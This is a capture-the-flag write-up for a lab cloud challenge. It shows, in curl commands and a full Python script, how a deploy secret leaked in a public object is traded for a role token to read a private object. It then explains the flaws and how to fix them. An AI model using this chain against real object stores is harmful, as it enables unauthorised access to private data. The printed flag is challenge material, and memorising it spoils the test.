---
title: "NCTF 2026: identity-prefix (object-store role escalation)"
description: "Climbing from role to role in an object store to read a private prefix."
date: 2026-11-30 13:10:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, cloud]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Cloud (object-store role escalation) |
| **Flag** | `NCTF{db84e01fef7c6ddf64cdc878}` |
| **Solved By** | **5KY11D01** |

---

![identity-prefix: overview](/assets/img/posts/nctf/nctf-identity-prefix-01-brief.svg){: .shadow .rounded-10 }


### identity-prefix write-up

A small "cloud" service stores objects by prefix (`public/...` readable by everyone, `private/...` not). The flag is in `private/`. We escalate privileges to read it. The same exploit works for the whole `*-prefix` family (artifacts, backup, billing, cdn, gateway, identity).

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Endpoints

- `GET /list?prefix=public/` returns the list of public keys.
- `GET /get?key=<key>` returns an object's `body`.
- `GET /assume?secret=<deploy_secret>` exchanges a secret for a role token (`X-Role-Token`).
- `GET /get?key=<private key>` with the `X-Role-Token` header reads a private object.

#### Exploitation

List public objects, read each one, and find a leaked `deploy_secret`:

```bash
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/list?prefix=public/"
# {"keys": ["public/README.md", "public/deploy.txt", "public/logo.png"]}
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/get?key=public/deploy.txt"
# {"body": "...\ndeploy_secret=s3cr3t-deploy-xxxxx\n"}
```

Assume the role with that secret, then read `private/flag` directly (listing `private/` stays blocked, but direct read by known name works):

```bash
curl -s "https://xe3my7kfu4t3fftd.t.ctf.tg/assume?secret=s3cr3t-deploy-xxxxx"
# {"role": "backup-restore", "token": "ROLE-TOKEN-aaaabbbbcccc"}
curl -s -H "X-Role-Token: ROLE-TOKEN-aaaabbbbcccc" \
     "https://xe3my7kfu4t3fftd.t.ctf.tg/get?key=private/flag"
# {"body": "NCTF{db84e01fef7c6ddf64cdc878}"}
```

Full exploit:

```python
import re, sys, requests
base = sys.argv[1].rstrip("/")
keys = requests.get(f"{base}/list", params={"prefix": "public/"}).json()["keys"]
secret = None
for key in keys:
    body = requests.get(f"{base}/get", params={"key": key}).json().get("body", "")
    m = re.search(r"deploy_secret=(\S+)", body)
    if m: secret = m.group(1)
token = requests.get(f"{base}/assume", params={"secret": secret}).json()["token"]
body = requests.get(f"{base}/get", params={"key": "private/flag"},
                    headers={"X-Role-Token": token}).json()["body"]
print(re.search(r"NCTF\{[^}]+\}", body).group(0))
```

**Flag:** `NCTF{db84e01fef7c6ddf64cdc878}`

#### The logic and the flaws

Three classic cloud mistakes. (a) A **deploy secret stored in a public object**, readable by anyone. (b) That secret lets you **assume a privileged role** (`backup-restore`) with no other control (no origin restriction, no limit). (c) **Inconsistent authorization:** listing `private/` is forbidden, but reading a private object by exact name is allowed once you present the role token; since `private/flag` is guessable, name obscurity protects nothing. A public secret opens the door to a role that reads private data.

#### How to fix every flaw

- **Never store a secret in a public object.** Scan buckets for secrets, and move sensitive config into a vault/KMS, out of served objects.
- **Harden `/assume`:** a deploy secret should not be enough to obtain a role from outside. Require strong authentication, restrict by IP/origin, bind the token to a context, expire it quickly, and make it revocable.
- **Consistent authorization and least privilege:** if `list` on `private/` is forbidden, `get` on `private/*` should be too (unless explicitly needed). The `backup-restore` role should not be able to read the flag; apply policies that limit exactly which keys each role can read.
- **Do not rely on "secret" names:** security must never depend on not guessing `private/flag`.


![identity-prefix: exploit run](/assets/img/posts/nctf/nctf-identity-prefix-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
